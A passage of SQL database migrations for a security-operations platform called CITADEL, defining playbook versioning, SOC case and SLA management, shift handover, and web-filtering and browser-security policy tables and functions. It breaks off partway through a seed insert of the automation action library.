     where p.id = soar_playbook_version.playbook_id and p.tenant_id = current_tenant()))
  with check (is_service_role() or exists (
    select 1 from soar_playbook p
     where p.id = soar_playbook_version.playbook_id and p.tenant_id = current_tenant()));

-- the action library is builtin (tenant_id null) or tenant-owned
alter table soar_action enable row level security;
drop policy if exists action_read on soar_action;
create policy action_read on soar_action for select
  using (builtin or is_service_role() or tenant_id = current_tenant());
drop policy if exists action_write on soar_action;
create policy action_write on soar_action for all
  using (is_service_role() or (tenant_id = current_tenant() and not builtin))
  with check (is_service_role() or (tenant_id = current_tenant() and not builtin));

-- A published version is immutable. Editing a definition in place would let a
-- running execution's behaviour change underneath it — the exact thing
-- SOR-BR-02 forbids.
create or replace function fn_version_immutable() returns trigger
language plpgsql as $$
begin
  raise exception 'playbook versions are immutable; publish a new version (attempted %)', tg_op
    using errcode = 'insufficient_privilege';
end $$;

-- UPDATE only: DELETE must stay possible so that dropping a tenant or a
-- playbook can cascade. Nothing in the API exposes a version delete.
drop trigger if exists trg_version_immutable on soar_playbook_version;
create trigger trg_version_immutable before update on soar_playbook_version
  for each row execute function fn_version_immutable();

```


## `20260729001500_soc.sql`

```sql
-- ============================================================================
-- CITADEL — 1500 SOC OPERATIONS
--
-- Detection without an operating model produces alerts nobody owns. This is the
-- layer the team actually works in: cases, ownership, SLA, handover, escalation.
--
-- Design commitments:
--   SOC-BR-01  a case has exactly one accountable owner at all times
--   SOC-BR-02  the SLA clock starts at case creation, not at first human touch
--   SOC-BR-03  handover requires explicit acceptance by the incoming shift
--   SOC-BR-04  escalation paths are per severity and never a single person
--   SOC-BR-05  case notes are append-only; corrections are additions
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type case_state as enum
    ('new','assigned','investigating','pending_customer','escalated','resolved','closed');
  create type handover_state as enum ('draft','offered','accepted','rejected','expired');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- SLA DEFINITIONS — SOC-BR-02
-- ==========================================================================
create table soc_sla (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  severity      text not null check (severity in ('low','medium','high','critical')),
  -- time to first meaningful action, and time to resolution
  ack_minutes   integer not null check (ack_minutes > 0),
  resolve_minutes integer not null check (resolve_minutes > 0),
  -- SOC-AC-03: warn at a fraction of the budget, before the breach
  warn_at_pct   smallint not null default 80 check (warn_at_pct between 1 and 99),
  business_hours_only boolean not null default false,
  updated_by    uuid references principal(id),
  updated_at    timestamptz not null default now(),
  unique (tenant_id, severity)
);

-- ==========================================================================
-- ESCALATION MATRIX — SOC-BR-04
-- A tier with a single member is a single point of failure, so the check runs
-- against the array length, not against good intentions.
-- ==========================================================================
create table soc_escalation (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  severity    text not null check (severity in ('low','medium','high','critical')),
  tier        smallint not null check (tier between 1 and 4),
  -- SOC-BR-04: never a single individual
  members     uuid[] not null check (array_length(members, 1) >= 2),
  ack_minutes integer not null default 15 check (ack_minutes > 0),
  channel     text not null default 'in-app',
  unique (tenant_id, severity, tier)
);

-- ==========================================================================
-- CASES
-- ==========================================================================
create table soc_case (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  reference     text not null,
  title         text not null,
  severity      text not null check (severity in ('low','medium','high','critical')),
  state         case_state not null default 'new',
  -- provenance: a case usually derives from an XDR incident but need not
  incident_id   uuid references xdr_incident(id) on delete set null,
  source        text not null default 'manual'
                check (source in ('manual','xdr','siem','edr','soar','customer')),
  owner_id      uuid references principal(id),
  owner_since   timestamptz,
  -- SOC-BR-02: the clock, fixed at creation
  sla_id        uuid references soc_sla(id),
  ack_due_at    timestamptz,
  resolve_due_at timestamptz,
  acked_at      timestamptz,
  first_touch_at timestamptz,
  resolved_at   timestamptz,
  closed_at     timestamptz,
  disposition   text check (disposition in
                  ('true_positive','false_positive','benign','duplicate','no_action')),
  breach_ack    boolean not null default false,
  breach_resolve boolean not null default false,
  breach_cause  text,
  escalation_tier smallint not null default 0,
  tags          text[] not null default '{}',
  created_by    uuid references principal(id),
  created_at    timestamptz not null default now(),
  unique (tenant_id, reference),
  -- SOC-E-005: a closed case always carries a disposition
  constraint close_needs_disposition
    check (state <> 'closed' or disposition is not null)
);
create index soc_case_owner on soc_case (tenant_id, owner_id, resolve_due_at)
  where state not in ('closed','resolved');
create index soc_case_due on soc_case (tenant_id, resolve_due_at)
  where state not in ('closed','resolved');

-- SOC-BR-05: append-only. Corrections are new notes referencing the original.
create table soc_case_note (
  id          bigserial primary key,
  case_id     uuid not null references soc_case(id) on delete cascade,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  author_id   uuid references principal(id),
  body        text not null,
  kind        text not null default 'note'
              check (kind in ('note','correction','system','handover','escalation')),
  corrects_id bigint references soc_case_note(id),
  created_at  timestamptz not null default now()
);
create index soc_note_case on soc_case_note (case_id, created_at);

create table soc_case_event (
  id          bigserial primary key,
  case_id     uuid not null references soc_case(id) on delete cascade,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  kind        text not null,
  from_value  text,
  to_value    text,
  actor_id    uuid references principal(id),
  at          timestamptz not null default now()
);
create index soc_case_event_case on soc_case_event (case_id, at);

-- ==========================================================================
-- SHIFT HANDOVER — SOC-BR-03
-- ==========================================================================
create table soc_shift (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  starts_at   timestamptz not null,
  ends_at     timestamptz not null,
  lead_id     uuid references principal(id),
  members     uuid[] not null default '{}',
  check (ends_at > starts_at),
  unique (tenant_id, name, starts_at)
);

create table soc_handover (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  from_shift_id uuid references soc_shift(id) on delete set null,
  to_shift_id   uuid references soc_shift(id) on delete set null,
  from_user_id  uuid references principal(id),
  to_user_id    uuid references principal(id),
  state         handover_state not null default 'offered',
  summary       text not null,
  case_ids      uuid[] not null default '{}',
  offered_at    timestamptz not null default now(),
  expires_at    timestamptz not null default now() + interval '2 hours',
  accepted_at   timestamptz,
  accepted_by   uuid references principal(id),
  rejected_reason text,
  -- SOC-AC-02: until accepted, accountability has not moved
  constraint accept_not_self
    check (accepted_by is null or from_user_id is null or accepted_by <> from_user_id)
);
create index soc_handover_pending on soc_handover (tenant_id, expires_at)
  where state = 'offered';

-- ==========================================================================
-- FUNCTIONS
-- ==========================================================================

/**
 * Open a case with its SLA clock already running. SOC-BR-02: the deadlines are
 * computed from creation, so a case that sits unlooked-at for an hour has
 * already spent an hour of its budget — which is the truth.
 */
create or replace function soc_open_case(
  p_tenant uuid, p_title text, p_severity text,
  p_source text default 'manual', p_incident uuid default null,
  p_owner uuid default null, p_by uuid default null)
returns table (out_case uuid, out_reference text, out_ack_due timestamptz,
               out_resolve_due timestamptz, out_auto_assigned boolean)
language plpgsql as $$
declare
  v_sla soc_sla%rowtype; v_ref text; v_id uuid; v_owner uuid := p_owner;
  v_auto boolean := false; v_members uuid[]; v_n bigint;
begin
  select * into v_sla from soc_sla
   where tenant_id = p_tenant and severity = p_severity;

  select count(*) + 1 into v_n from soc_case where tenant_id = p_tenant;
  v_ref := 'CASE-' || to_char(now(), 'YYYYMM') || '-' || lpad(v_n::text, 4, '0');

  -- SOC-AC-01: no owner supplied means the escalation matrix names one, so
  -- SOC-BR-01 (exactly one accountable owner) holds from the first second.
  if v_owner is null then
    select members into v_members from soc_escalation
     where tenant_id = p_tenant and severity = p_severity and tier = 1;
    if v_members is not null and array_length(v_members, 1) > 0 then
      v_owner := v_members[1];
      v_auto := true;
    end if;
  end if;

  insert into soc_case (tenant_id, reference, title, severity, source, incident_id,
                        owner_id, owner_since, sla_id, state,
                        ack_due_at, resolve_due_at, created_by)
  values (p_tenant, v_ref, p_title, p_severity, p_source, p_incident,
          v_owner, case when v_owner is not null then now() end,
          v_sla.id, (case when v_owner is null then 'new' else 'assigned' end)::case_state,
          case when v_sla.id is not null
               then now() + (v_sla.ack_minutes || ' minutes')::interval end,
          case when v_sla.id is not null
               then now() + (v_sla.resolve_minutes || ' minutes')::interval end,
          p_by)
  returning id into v_id;

  insert into soc_case_event (case_id, tenant_id, kind, to_value, actor_id)
  values (v_id, p_tenant, 'created', p_severity, p_by);
  if v_owner is not null then
    insert into soc_case_event (case_id, tenant_id, kind, to_value, actor_id)
    values (v_id, p_tenant, 'assigned', v_owner::text,
            case when v_auto then null else p_by end);
  end if;

  return query select v_id, v_ref,
    (select ack_due_at from soc_case where id = v_id),
    (select resolve_due_at from soc_case where id = v_id), v_auto;
end $$;

/**
 * SLA risk across open cases. SOC-AC-03 wants the warning *before* the breach,
 * so this reports the consumed fraction of the budget, not the elapsed time.
 */
create or replace function soc_sla_risk(p_tenant uuid)
returns table (case_id uuid, reference text, title text, severity text,
               owner_id uuid, state case_state,
               ack_pct numeric, resolve_pct numeric,
               minutes_remaining numeric, risk text)
language sql stable as $$
  select c.id, c.reference, c.title, c.severity, c.owner_id, c.state,
         case when c.ack_due_at is null or c.acked_at is not null then null
              else round(100.0 * extract(epoch from (now() - c.created_at))
                   / nullif(extract(epoch from (c.ack_due_at - c.created_at)), 0), 1) end,
         case when c.resolve_due_at is null then null
              else round(100.0 * extract(epoch from (now() - c.created_at))
                   / nullif(extract(epoch from (c.resolve_due_at - c.created_at)), 0), 1) end,
         case when c.resolve_due_at is null then null
              else round(extract(epoch from (c.resolve_due_at - now())) / 60.0, 1) end,
         case
           when c.resolve_due_at is null then 'no_sla'
           when now() > c.resolve_due_at then 'breached'
           when now() > c.created_at + (c.resolve_due_at - c.created_at)
                * (coalesce(s.warn_at_pct, 80) / 100.0) then 'at_risk'
           else 'on_track'
         end
    from soc_case c
    left join soc_sla s on s.id = c.sla_id
   where c.tenant_id = p_tenant and c.state not in ('closed','resolved')
   order by c.resolve_due_at nulls last;
$$;

/** Record breaches that have actually occurred. SOC-E-003: cause is captured. */
create or replace function soc_sla_sweep(p_tenant uuid)
returns table (out_warned integer, out_breached integer)
language plpgsql as $$
declare v_warn integer := 0; v_breach integer := 0;
begin
  with b as (
    update soc_case c
       set breach_resolve = true,
           breach_cause = coalesce(c.breach_cause,
             case when c.owner_id is null then 'unowned past deadline'
                  else 'resolution deadline passed' end)
     where c.tenant_id = p_tenant and not c.breach_resolve
       and c.resolve_due_at is not null and now() > c.resolve_due_at
       and c.state not in ('closed','resolved')
     returning c.id)
  select count(*)::int into v_breach from b;

  with a as (
    update soc_case c
       set breach_ack = true
     where c.tenant_id = p_tenant and not c.breach_ack and c.acked_at is null
       and c.ack_due_at is not null and now() > c.ack_due_at
       and c.state not in ('closed','resolved')
     returning c.id)
  select count(*)::int into v_warn from a;

  return query select v_warn, v_breach;
end $$;

/** Workload distribution — SOC-FR-05 needs a fair picture before it suggests. */
create or replace function soc_workload(p_tenant uuid)
returns table (owner_id uuid, display_name text, open_cases bigint,
               critical_cases bigint, at_risk bigint, oldest_hours numeric)
language sql stable as $$
  select c.owner_id, p.display_name,
         count(*),
         count(*) filter (where c.severity = 'critical'),
         count(*) filter (where c.resolve_due_at is not null
                            and now() > c.created_at
                                + (c.resolve_due_at - c.created_at) * 0.8),
         round(max(extract(epoch from (now() - c.created_at))) / 3600.0, 1)
    from soc_case c
    left join principal p on p.id = c.owner_id
   where c.tenant_id = p_tenant and c.state not in ('closed','resolved')
   group by c.owner_id, p.display_name
   order by count(*) desc;
$$;

/** Expire handovers nobody accepted. SOC-AC-02: accountability stays put. */
create or replace function soc_expire_handovers(p_tenant uuid)
returns integer language plpgsql as $$
declare n integer;
begin
  with e as (
    update soc_handover set state = 'expired'
     where tenant_id = p_tenant and state = 'offered' and expires_at < now()
     returning id)
  select count(*)::int into n from e;
  return n;
end $$;

create or replace view v_soc_case as
select c.*,
       p.display_name as owner_name,
       (select count(*) from soc_case_note n where n.case_id = c.id) as notes,
       case when c.resolve_due_at is null then null
            when now() > c.resolve_due_at then 'breached'
            when now() > c.created_at + (c.resolve_due_at - c.created_at) * 0.8
              then 'at_risk' else 'on_track' end as sla_status,
       i.title as incident_title
  from soc_case c
  left join principal p on p.id = c.owner_id
  left join xdr_incident i on i.id = c.incident_id;

-- SOC-BR-05: append-only enforced by the database, not by discipline.
create or replace function fn_note_append_only() returns trigger
language plpgsql as $$
begin
  raise exception 'case notes are append-only; add a correction note (attempted %)', tg_op
    using errcode = 'insufficient_privilege';
end $$;

drop trigger if exists trg_note_append_only on soc_case_note;
create trigger trg_note_append_only before update on soc_case_note
  for each row execute function fn_note_append_only();

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['soc_sla','soc_escalation','soc_case','soc_case_note',
                     'soc_case_event','soc_shift','soc_handover'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

```


## `20260729001600_web.sql`

```sql
-- ============================================================================
-- CITADEL — 1600 BROWSER SECURITY + WEB CONTROL
--
-- The browser is where the work happens and where the phishing lands. These two
-- modules share a taxonomy deliberately: a category decision made once is
-- enforced by the gateway and by the browser extension identically, otherwise
-- users learn which path is laxer.
--
-- Browser Security commitments:
--   BRW-BR-01  credential-reuse detection is hash-only; plaintext never leaves
--   BRW-BR-02  a block states its reason and offers a request-access path
--   BRW-BR-03  extension policy is allow-list based
--   BRW-BR-04  collection is limited to security-relevant events, disclosed
--
-- Web Control commitments:
--   WEB-BR-01  TLS inspection excludes sensitive categories by configuration
--   WEB-BR-02  policy is identical on-network and off-network
--   WEB-BR-03  block pages name the category and offer an appeal
--   WEB-BR-04  appeals are actioned within one business day
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type web_decision as enum ('allow','block','warn','isolate','inspect_bypass');
  create type appeal_state as enum ('open','approved','rejected','withdrawn');
  create type ext_state    as enum ('approved','blocked','pending','unreviewed');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- CATEGORY TAXONOMY — shared by both modules
-- ==========================================================================
create table web_category (
  key           text primary key,
  name          text not null,
  parent_key    text references web_category(key),
  risk          text not null default 'low'
                check (risk in ('low','medium','high','critical')),
  -- WEB-BR-01: privacy-sensitive categories default to never being decrypted
  privacy_sensitive boolean not null default false,
  default_decision web_decision not null default 'allow',
  description   text
);

create table web_site_category (
  id          bigserial primary key,
  tenant_id   uuid references tenant(id) on delete cascade,   -- null = global feed
  domain      text not null,
  category_key text not null references web_category(key),
  confidence  smallint not null default 100 check (confidence between 0 and 100),
  source      text not null default 'feed'
              check (source in ('feed','override','appeal','ml')),
  set_by      uuid references principal(id),
  set_at      timestamptz not null default now(),
  unique (tenant_id, domain, category_key)
);
create index web_site_domain on web_site_category (domain);

-- ==========================================================================
-- WEB POLICY — WEB-BR-02: one policy, evaluated identically wherever the
-- endpoint is. `applies_off_network` exists only to prove the default is true;
-- a rule may not be on-network-only.
-- ==========================================================================
create table web_policy (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  is_default  boolean not null default false,
  -- ordered rules; first match wins, evaluated by web_resolve()
  default_decision web_decision not null default 'allow',
  -- WEB-E-001: an uncategorised site gets this, and is queued for classification
  unknown_decision web_decision not null default 'warn',
  -- WEB-E-003: the endpoint enforces the last known-good policy when offline
  offline_behaviour text not null default 'last_known_good'
              check (offline_behaviour in ('last_known_good','allow_all','block_all')),
  -- Time-of-day rules mean nothing without the zone they are written in.
  -- "block social 09:30-18:30" is a statement about the office, not about UTC.
  timezone    text not null default 'Asia/Kolkata',
  created_by  uuid references principal(id),
  created_at  timestamptz not null default now(),
  unique (tenant_id, name)
);

create table web_rule (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  policy_id     uuid not null references web_policy(id) on delete cascade,
  sequence      integer not null,
  category_key  text references web_category(key),
  domain        text,
  decision      web_decision not null,
  -- WEB-FR-02: scoping by group, time and location
  access_role_id uuid references access_role(id) on delete cascade,
  principal_id  uuid references principal(id) on delete cascade,
  days          smallint[],
  start_time    time,
  end_time      time,
  site_id       uuid references site(id) on delete cascade,
  -- WEB-BR-02: a rule cannot be made on-network-only
  applies_off_network boolean not null default true
                check (applies_off_network),
  bandwidth_kbps integer,
  reason        text,
  enabled       boolean not null default true,
  unique (policy_id, sequence),
  constraint rule_needs_a_subject check (category_key is not null or domain is not null)
);
create index web_rule_policy on web_rule (policy_id, sequence) where enabled;

-- ==========================================================================
-- TLS INSPECTION SCOPE — WEB-BR-01
-- ==========================================================================
create table web_tls_config (
  tenant_id     uuid primary key references tenant(id) on delete cascade,
  enabled       boolean not null default false,
  -- categories never decrypted, whatever else is configured
  excluded_categories text[] not null default '{finance,health,government,legal}',
  -- WEB-E-002: pinned hosts bypass with a log rather than breaking silently
  bypass_on_failure boolean not null default true,
  updated_by    uuid references principal(id),
  updated_at    timestamptz not null default now()
);

-- ==========================================================================
-- REQUEST LOG — the evidence trail for both modules
-- ==========================================================================
create table web_request (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid references host(id) on delete set null,
  principal_id uuid references principal(id) on delete set null,
  user_name   text,
  url         text not null,
  domain      text not null,
  category_key text references web_category(key),
  decision    web_decision not null,
  matched_rule uuid references web_rule(id) on delete set null,
  reason      text,
  off_network boolean not null default false,
  tls_inspected boolean not null default false,
  tls_bypass_reason text,
  bytes       bigint,
  latency_ms  integer,
  occurred_at timestamptz not null default now()
);
create index web_request_time on web_request (tenant_id, occurred_at desc);
create index web_request_blocked on web_request (tenant_id, occurred_at desc)
  where decision = 'block';
create index web_request_domain on web_request (tenant_id, domain);

-- WEB-BR-03/04: appeals are first-class, with a deadline
create table web_appeal (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  domain        text not null,
  current_category text references web_category(key),
  requested_category text references web_category(key),
  requested_by  uuid references principal(id),
  justification text not null,
  state         appeal_state not null default 'open',
  -- WEB-BR-04: one business day
  due_at        timestamptz not null default now() + interval '1 day',
  decided_by    uuid references principal(id),
  decided_at    timestamptz,
  decision_note text,
  created_at    timestamptz not null default now()
);
create index web_appeal_open on web_appeal (tenant_id, due_at) where state = 'open';

-- WEB-FR-07: shadow IT
create table web_shadow_it (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  application text not null,
  domain      text not null,
  category_key text references web_category(key),
  users       integer not null default 0,
  bytes       bigint not null default 0,
  risk_score  smallint not null default 50 check (risk_score between 0 and 100),
  sanctioned  boolean not null default false,
  first_seen  timestamptz not null default now(),
  last_seen   timestamptz not null default now(),
  unique (tenant_id, domain)
);

-- ==========================================================================
-- BROWSER SECURITY
-- ==========================================================================
create table browser_policy (
  tenant_id     uuid primary key references tenant(id) on delete cascade,
  block_phishing boolean not null default true,
  block_malicious_downloads boolean not null default true,
  -- BRW-BR-03: allow-list, not deny-list
  extension_mode text not null default 'allowlist'
                check (extension_mode in ('allowlist','monitor')),
  -- BRW-BR-01: only hashes are ever compared
  credential_protection boolean not null default true,
  credential_action text not null default 'block'
                check (credential_action in ('block','warn')),
  isolation_categories text[] not null default '{uncategorised,newly_registered}',
  -- BRW-E-003: for high-risk categories, an unavailable isolation service fails closed
  isolation_fail_closed boolean not null default true,
  -- BRW-BR-04: what we collect, stated in the policy the user can be shown
  collection_notice text not null default
    'CITADEL records blocked pages, blocked downloads, credential-reuse events and '
    || 'extension installations. General browsing history is not collected.',
  updated_by    uuid references principal(id),
  updated_at    timestamptz not null default now()
);

/**
 * BRW-BR-01. The endpoint computes a salted hash of the corporate password at
 * enrolment and stores nothing else. Comparison happens against this row; the
 * plaintext never crosses the wire, so the worst case for this table is that
 * an attacker learns a hash they already needed the password to produce.
 */
create table browser_credential_hash (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  principal_id uuid not null references principal(id) on delete cascade,
  -- sha256(salt || password); salt is per principal and per rotation
  hash         text not null check (hash ~ '^[a-f0-9]{64}$'),
  salt         text not null,
  algorithm    text not null default 'sha256',
  rotated_at   timestamptz not null default now(),
  unique (tenant_id, principal_id)
);

create table browser_extension (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  extension_id text not null,
  name        text not null,
  version     text,
  browser     text not null default 'chrome'
              check (browser in ('chrome','edge','firefox','safari')),
  permissions text[] not null default '{}',
  risk_score  smallint not null default 50 check (risk_score between 0 and 100),
  state       ext_state not null default 'unreviewed',
  installs    integer not null default 0,
  reviewed_by uuid references principal(id),
  reviewed_at timestamptz,
  note        text,
  unique (tenant_id, extension_id, browser)
);

create table browser_event (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid references host(id) on delete set null,
  principal_id uuid references principal(id) on delete set null,
  user_name   text,
  kind        text not null check (kind in
                ('page_blocked','download_blocked','credential_reuse',
                 'extension_blocked','isolation_started','phishing_warned')),
  url         text,
  domain      text,
  detail      jsonb not null default '{}',
  -- BRW-BR-02: every block carries a reason and an appeal route
  reason      text not null,
  appeal_url  text,
  occurred_at timestamptz not null default now()
);
create index browser_event_time on browser_event (tenant_id, occurred_at desc);
create index browser_event_kind on browser_event (tenant_id, kind, occurred_at desc);

-- ==========================================================================
-- RESOLUTION
-- ==========================================================================

/**
 * Resolve a web request against policy. WEB-BR-02: `p_off_network` is accepted
 * so it can be recorded, and deliberately does not participate in the decision.
 * Precedence: explicit domain rule > category rule > unknown handling > default.
 */
create or replace function web_resolve(
  p_tenant uuid, p_domain text, p_principal uuid default null,
  p_off_network boolean default false, p_at timestamptz default now())
returns table (out_decision web_decision, out_category text, out_rule uuid,
               out_reason text, out_inspect boolean)
language plpgsql stable as $$
declare
  v_policy web_policy%rowtype;
  v_cat text; v_privacy boolean;
  v_rule_id uuid; v_dec web_decision; v_reason text;
  v_tls web_tls_config%rowtype;
  v_inspect boolean := false;
  v_local timestamp;
  v_dow smallint;
  v_time time;
begin
  select * into v_policy from web_policy
   where tenant_id = p_tenant and is_default limit 1;
  if found then
    v_local := p_at at time zone v_policy.timezone;
    v_dow   := extract(dow from v_local)::smallint;
    v_time  := v_local::time;
  end if;
  if not found then
    return query select 'allow'::web_decision, null::text, null::uuid,
      'no web policy configured'::text, false;
    return;
  end if;

  -- categorisation: tenant override beats the global feed, then parent-domain
  -- inheritance, then the transparent heuristics. web_classify() is defined in
  -- migration 1800; before it exists this falls back to the direct lookup.
  begin
    -- alias the OUT parameter: web_resolve also declares out_category, and an
    -- unqualified reference is ambiguous. Same class of bug as XDR's
    -- out_incident collision in Phase 3.
    select wc.out_category into v_cat
      from web_classify(p_tenant, p_domain) wc;
  exception when undefined_function then
    select c.category_key into v_cat
      from web_site_category c
     where c.domain = p_domain and (c.tenant_id = p_tenant or c.tenant_id is null)
     order by (c.tenant_id is not null) desc, c.confidence desc
     limit 1;
  end;

  -- first matching enabled rule, in sequence
  select r.id, r.decision, coalesce(r.reason, '')
    into v_rule_id, v_dec, v_reason
    from web_rule r
   where r.policy_id = v_policy.id and r.enabled
     and (r.domain is null or r.domain = p_domain)
     and (r.category_key is null or r.category_key = v_cat)
     and (r.principal_id is null or r.principal_id = p_principal)
     and (r.access_role_id is null or exists (
           select 1 from access_role_assignment ara
            where ara.role_id = r.access_role_id and ara.principal_id = p_principal))
     and (r.days is null or v_dow = any(r.days))
     and (r.start_time is null or r.end_time is null
          or (r.start_time <= r.end_time
              and v_time between r.start_time and r.end_time)
          or (r.start_time > r.end_time
              and (v_time >= r.start_time or v_time <= r.end_time)))
   -- Specificity before order, as device control does with serial over vendor.
   -- An administrator who writes a rule naming one domain means that domain,
   -- and should not have to renumber the whole policy to be heard.
   order by (r.domain is not null) desc, r.sequence
   limit 1;

  if not found then
    if v_cat is null then
      v_dec := v_policy.unknown_decision;
      v_reason := 'site not categorised; queued for classification';
    else
      v_dec := v_policy.default_decision;
      v_reason := 'no rule matched; policy default';
    end if;
  elsif v_reason = '' then
    v_reason := case v_dec
      when 'block' then format('blocked by policy (%s)', coalesce(v_cat, 'uncategorised'))
      when 'warn'  then format('warning issued (%s)', coalesce(v_cat, 'uncategorised'))
      else format('permitted (%s)', coalesce(v_cat, 'uncategorised')) end;
  end if;

  -- WEB-BR-01: inspection scope, computed after the access decision
  select * into v_tls from web_tls_config where tenant_id = p_tenant;
  if found and v_tls.enabled then
    select wc.privacy_sensitive into v_privacy from web_category wc where wc.key = v_cat;
    v_inspect := not (coalesce(v_cat, '') = any(v_tls.excluded_categories))
                 and not coalesce(v_privacy, false);
  end if;

  return query select v_dec, v_cat, v_rule_id, v_reason, v_inspect;
end $$;

/**
 * BRW-BR-01. The endpoint sends a hash; this compares it. A match on a domain
 * that is not corporate is credential reuse. There is no code path here that
 * accepts a password, which is the point.
 */
create or replace function browser_check_credential(
  p_tenant uuid, p_principal uuid, p_hash text, p_domain text)
returns table (out_reuse boolean, out_action text, out_reason text)
language plpgsql stable as $$
declare v_stored text; v_pol browser_policy%rowtype; v_corporate boolean;
begin
  if p_hash !~ '^[a-f0-9]{64}$' then
    raise exception 'credential comparison accepts a sha256 hex digest only'
      using errcode = 'invalid_parameter_value';
  end if;

  select * into v_pol from browser_policy where tenant_id = p_tenant;
  if not found or not v_pol.credential_protection then
    return query select false, 'allow'::text, 'credential protection disabled'::text;
    return;
  end if;

  select hash into v_stored from browser_credential_hash
   where tenant_id = p_tenant and principal_id = p_principal;
  if not found or v_stored <> p_hash then
    return query select false, 'allow'::text, 'not a corporate credential'::text;
    return;
  end if;

  -- corporate sites are where the password is supposed to go
  select exists (
    select 1 from web_site_category c
     where c.domain = p_domain and c.tenant_id = p_tenant
       and c.category_key = 'corporate') into v_corporate;

  if v_corporate then
    return query select false, 'allow'::text, 'corporate site'::text;
    return;
  end if;

  return query select true, v_pol.credential_action,
    format('corporate credential entered on %s', p_domain);
end $$;

/** Appeals past their business-day deadline. WEB-BR-04 measured, not asserted. */
create or replace function web_appeal_sla(p_tenant uuid)
returns table (open_appeals bigint, overdue bigint, avg_hours numeric)
language sql stable as $$
  select count(*) filter (where state = 'open'),
         count(*) filter (where state = 'open' and due_at < now()),
         round(avg(extract(epoch from (decided_at - created_at)) / 3600.0)
               filter (where decided_at is not null)::numeric, 1)
    from web_appeal where tenant_id = p_tenant;
$$;

create or replace view v_web_activity as
select r.*, h.hostname, c.name as category_name, c.risk as category_risk
  from web_request r
  left join host h on h.id = r.host_id
  left join web_category c on c.key = r.category_key;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['web_policy','web_rule','web_tls_config','web_request',
                     'web_appeal','web_shadow_it','browser_policy',
                     'browser_credential_hash','browser_extension','browser_event'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

-- taxonomy is global reference data; site categorisation may be global or tenant
alter table web_category enable row level security;
drop policy if exists cat_read on web_category;
create policy cat_read on web_category for select using (true);
drop policy if exists cat_write on web_category;
create policy cat_write on web_category for all
  using (is_service_role()) with check (is_service_role());

alter table web_site_category enable row level security;
drop policy if exists site_cat_read on web_site_category;
create policy site_cat_read on web_site_category for select
  using (tenant_id is null or is_service_role() or tenant_id = current_tenant());
drop policy if exists site_cat_write on web_site_category;
create policy site_cat_write on web_site_category for all
  using (is_service_role() or tenant_id = current_tenant())
  with check (is_service_role() or tenant_id = current_tenant());

```


## `20260729001700_phase4_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 1700 PHASE 4 SEED
-- Permissions, SOAR action library, web category taxonomy, and demo wiring.
-- ============================================================================
set search_path = citadel, public;

-- ------------------------------------------------------------ permissions --
insert into permission (key, category, description, risk) values
 ('soar.view','automation','View playbooks and executions','normal'),
 ('soar.playbook.write','automation','Create or edit playbooks','sensitive'),
 ('soar.playbook.enable','automation','Enable a playbook for live triggering','sensitive'),
 ('soar.execute','automation','Manually execute a playbook','sensitive'),
 ('soar.approve','automation','Approve a paused playbook step','sensitive'),
 ('soar.action.custom','automation','Register a custom action with code execution','critical'),
 ('soc.case.view','soc','View cases','normal'),
 ('soc.case.own','soc','Take ownership of a case','normal'),
 ('soc.case.assign','soc','Assign cases to others','sensitive'),
 ('soc.case.close','soc','Close a case with a disposition','normal'),
 ('soc.sla.write','soc','Configure SLA definitions','sensitive'),
 ('soc.handover','soc','Perform or accept a shift handover','normal'),
 ('soc.quality.review','soc','Perform quality review on closed cases','sensitive'),
 ('browser.view','web','View browser policy and activity','normal'),
 ('browser.policy.write','web','Modify browser policy','sensitive'),
 ('browser.extension.approve','web','Approve a browser extension','sensitive'),
 ('browser.isolation.config','web','Configure isolation rules','sensitive'),
 ('web.view','web','View web policy and activity','normal'),
 ('web.policy.write','web','Modify web policy','sensitive'),
 ('web.tls.configure','web','Configure TLS inspection scope','critical'),
 ('web.category.override','web','Override a category assignment','sensitive')
on conflict (key) do nothing;

-- ==========================================================================
-- SOAR ACTION LIBRARY — SOR-FR-05
-- `destructive` and `reversible` are the two flags that drive SOR-BR-01, so
-- they are set with care: "reversible" means the platform itself can undo it,
-- not that a human could eventually put things back.
-- ==========================================================================
insert into soar_action
 (key, category, description, destructive, reversible, requires_permission,
  input_schema, timeout_seconds) values
 -- endpoint
 ('endpoint.isolate','endpoint','Isolate a host, preserving the management channel',
